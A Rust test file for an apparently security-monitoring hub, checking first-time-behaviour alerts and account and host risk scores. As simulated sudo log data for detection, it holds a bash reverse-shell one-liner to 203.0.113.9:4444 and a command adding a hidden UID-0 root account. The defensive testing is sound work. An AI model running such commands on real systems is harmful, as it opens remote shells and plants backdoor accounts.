// Copyright (c) 2026 Gembit Soultan Shirazi <gembit.soultan@gmail.com>. All rights reserved.
// SPDX-License-Identifier: MIT

//! What an account never did before, from the event to the alert and the risk
//! of whom it is about.

#![allow(clippy::indexing_slicing)]

use pb::{Inventory, InventoryPart, LocalAccount, RiskKind, Severity};

use super::*;
use crate::habits::Habits;

const LIST: &str = "/wardeon.v1.RiskService/ListRisks";
const ONE: &str = "/wardeon.v1.RiskService/GetRisk";

const NEW_HOST: &str = "8e5d2b60-7f14-4c39-b2a8-36d90e1f7c45";
const NEW_HOUR: &str = "b47c9e13-5a20-4d78-8f6e-c2097ad1b364";
const HOURS: i64 = 3_600 * SEC;

impl Running {
    fn risks(&self, kind: RiskKind, filter: &str) -> Vec<pb::Risk> {
        let req = pb::ListRisksRequest {
            kind,
            filter: filter.into(),
            ..Default::default()
        };
        let res: pb::ListRisksResponse = self.call(LIST, &req.encode_to_vec()).unwrap();
        assert!(!res.partial && res.total as usize == res.risks.len());
        res.risks
    }

    fn risk(&self, kind: RiskKind, name: &str) -> Option<pb::Risk> {
        let name = name.to_owned();
        let req = pb::GetRiskRequest { kind, name }.encode_to_vec();
        self.call::<pb::GetRiskResponse>(ONE, &req).unwrap().risk
    }
}

/// Lets the hub in `dir` know for three weeks that ann works on db-01 at
/// another time of the day than now, and bob on web-01.
fn known(dir: &Dir) {
    let habits = Habits::open(dir.path()).unwrap().0;
    for day in (1..=21).rev() {
        for (user, host) in [("ann", "db-01"), ("bob", "web-01")] {
            let at = state::now() - day * 24 * HOURS + 12 * HOURS;
            let mut e = Event::new(at, "sshd", Limits::DEFAULT);
            for (n, v) in [
                ("event.action", "ssh-login"),
                ("event.outcome", "success"),
                ("user.name", user),
                ("host.name", host),
            ] {
                e.push_field(n, v);
            }
            habits.mark(&mut e, 1, at);
        }
    }
    habits.save(dir.path()).unwrap();
}

#[test]
fn what_an_account_never_did_raises_alerts_and_its_risk() {
    let dir = Dir::new();
    known(&dir);
    let hub = Running::start(&dir);
    let login = "Accepted password for ann from 10.0.0.9 port 52222 ssh2";
    hub.tells("sshd", login, &[]);
    hub.tells("sshd", login, &[]);
    for rule in [NEW_HOST, NEW_HOUR] {
        let alerts = hub.raised(rule);
        assert_eq!((alerts.len(), alerts[0].count), (1, 1), "{alerts:?}");
    }
    let alert = &hub.raised(NEW_HOST)[0];
    assert_eq!(alert.matched[0].field, "wardeon.first", "{alert:?}");
    assert_eq!(alert.matched[0].value, "host, hour");
    let marked = hub.search("exists(wardeon.first)", 10);
    assert_eq!(marked.len(), 1);
    // Nobody but the hub says what is new.
    let lie = [("wardeon.first", "host"), ("user.name", "bob")];
    hub.tells("sshd", "x", &lie);
    assert_eq!(hub.raised(NEW_HOST).len(), 1);
    assert_eq!(hub.search("exists(wardeon.first)", 10).len(), 1);

    let ann = &hub.risks(RiskKind::Account, "")[0];
    assert_eq!((ann.name.as_str(), ann.score), ("ann", 20));
    assert_eq!((ann.level, ann.alerts), (Severity::Medium, 2));
    let points: Vec<u32> = ann.reasons.iter().map(|r| r.points).collect();
    assert_eq!(points, [15, 5]);
    assert_eq!(ann.reasons[0].rule_id, NEW_HOST);
    assert_eq!(hub.risk(RiskKind::Account, "ANN").as_ref(), Some(ann));
    assert_eq!(hub.risk(RiskKind::Account, "bob"), None);
    assert_eq!(hub.risks(RiskKind::Host, "db"), []);

    // Names that somebody guesses are no accounts until a host says so.
    hub.push(&failed_logins(10, "203.0.113.9", state::now()))
        .unwrap();
    assert_eq!(hub.risks(RiskKind::Account, "").len(), 1);
    let host = hub.risk(RiskKind::Host, "web-01").unwrap();
    assert!(host.score > 20 && host.reasons.len() > 2, "{host:?}");
    assert_eq!(
        hub.risks(RiskKind::Host, "web"),
        hub.risks(RiskKind::Host, "")
    );

    // What somebody closed adds nothing.
    let close = pb::WorkOnAlertsRequest {
        ids: vec![ann.reasons[0].last_alert_id],
        status: AlertStatus::Closed,
        verdict: pb::Verdict::Expected,
        ..Default::default()
    };
    hub.call::<pb::WorkOnAlertsResponse>(WORK, &close.encode_to_vec())
        .unwrap();
    assert_eq!(hub.risk(RiskKind::Account, "ann").unwrap().score, 5);

    let none = pb::ListRisksRequest::default().encode_to_vec();
    let none = hub.call::<pb::ListRisksResponse>(LIST, &none);
    assert!(none.unwrap_err().contains("invalid_argument"));
}

#[test]
fn whoever_has_the_highest_score_comes_first_and_every_rule_counts_once() {
    let dir = Dir::new();
    let hub = Running::start(&dir);
    let (root, now) = ("/usr/sbin/useradd -o -u 0 svc", state::now());
    // ann does one thing that is bad, and anna some that are worse. One is an
    // alert that is written down again and again as it goes on.
    let sudo = |user: &str, what: &str| {
        let text = format!("{user} : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND={what}");
        hub.tells("sudo", &text, &[]);
    };
    let refused = "ann : user NOT in sudoers ; TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/ls";
    hub.tells("sudo", refused, &[]);
    for what in [root, "/usr/bin/bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"] {
        sudo("anna", what);
        sudo("anna", what);
    }
    for n in [12, 24, 48] {
        hub.push(&failed_logins(n, "203.0.113.9", now)).unwrap();
    }
    hub.tells(
        "useradd",
        "new user: name=svc, UID=0, GID=0, home=/, shell=/bin/sh",
        &[],
    );

    // Nobody is known here, until the host tells who is there.
    assert_eq!(hub.risks(RiskKind::Account, ""), []);
    let account = |name: &str| LocalAccount {
        name: name.into(),
        id: "1000".into(),
        ..LocalAccount::default()
    };
    let there = Inventory {
        accounts: vec![account("ann"), account("anna")],
        ..Inventory::default()
    };
    hub.is_set("web-01", &[]);
    hub.report("web-01", InventoryPart::Accounts, &there)
        .unwrap();
    let all = hub.risks(RiskKind::Account, "");
    let names: Vec<&str> = all.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names, ["anna", "ann"]);
    assert!(all[0].score > all[1].score, "{all:?}");
    assert_eq!(hub.risk(RiskKind::Account, "ann").as_ref(), Some(&all[1]));
    let page = |offset, limit| {
        let req = pb::ListRisksRequest {
            kind: RiskKind::Account,
            limit,
            offset,
            ..Default::default()
        };
        let res: pb::ListRisksResponse = hub.call(LIST, &req.encode_to_vec()).unwrap();
        (res.total, res.risks)
    };
    assert_eq!(page(1, 50), (2, vec![all[1].clone()]));
    assert_eq!(page(0, 1), (2, vec![all[0].clone()]));

    // A list has the first few reasons, and one host all of them.
    let listed = &hub.risks(RiskKind::Host, "")[0];
    let host = hub.risk(RiskKind::Host, "web-01").unwrap();
    assert!(host.reasons.len() > 3, "{host:?}");
    assert_eq!(listed.reasons, host.reasons[..3]);
    assert_eq!(listed.more_reasons as usize, host.reasons.len() - 3);
    let alerts = hub.alerts();
    assert_eq!(host.alerts as usize, alerts.len(), "each once: {host:?}");
    assert!(alerts.iter().any(|a| a.count > 20), "{alerts:?}");
}

#[test]
fn what_is_new_stays_so_in_a_batch_that_is_sent_again_and_in_a_search() {
    let dir = Dir::new();
    known(&dir);
    let hub = Running::start(&dir);
    let mut b = Batch::new();
    b.clear("web-01");
    let mut e = Event::new(state::now(), "sshd", Limits::DEFAULT);
    e.set_message("Accepted password for ann from 10.0.0.9 port 52222 ssh2");
    b.push(&e);
    // The same, and after it one that runs past its end.
    let mut broken = b.encode_to_vec();
    broken.extend_from_slice(&[0x12, 0x02, 0x22, 0x7f]);
    hub.call::<pb::PushResponse>(PUSH, &broken).unwrap_err();
    hub.push(&b).unwrap();
    assert_eq!(hub.raised(NEW_HOST).len(), 1);

    // A rule of one's own finds it among the events that are stored.
    let text = "title: New\nid: 7f1d8c52-5d1e-4b6e-9a40-2f1b7c9e0a11\nlevel: low\n\
        logsource:\n  category: first_time\ndetection:\n  a:\n    \
        wardeon.first|contains: host\n  condition: a\n";
    let ask = pb::TryRuleRequest {
        text: text.into(),
        hours: 1,
        ..Default::default()
    };
    let tried: pb::TryRuleResponse = hub.call(TRY_RULE, &ask.encode_to_vec()).unwrap();
    assert_eq!((&*tried.problem, tried.matches), ("", 1));
}

#[test]
fn a_hub_that_stops_remembers_what_it_learned() {
    let dir = Dir::new();
    known(&dir);
    let login = "Accepted password for ann from 10.0.0.9 port 52222 ssh2";
    for want in [1, 0] {
        let hub = Running::start(&dir);
        let before = hub.search("exists(wardeon.first)", 10).len();
        hub.tells("sshd", login, &[]);
        let now = hub.search("exists(wardeon.first)", 10).len();
        assert_eq!(now - before, want);
        assert!(hub.stop(Duration::from_secs(8)));
    }
}
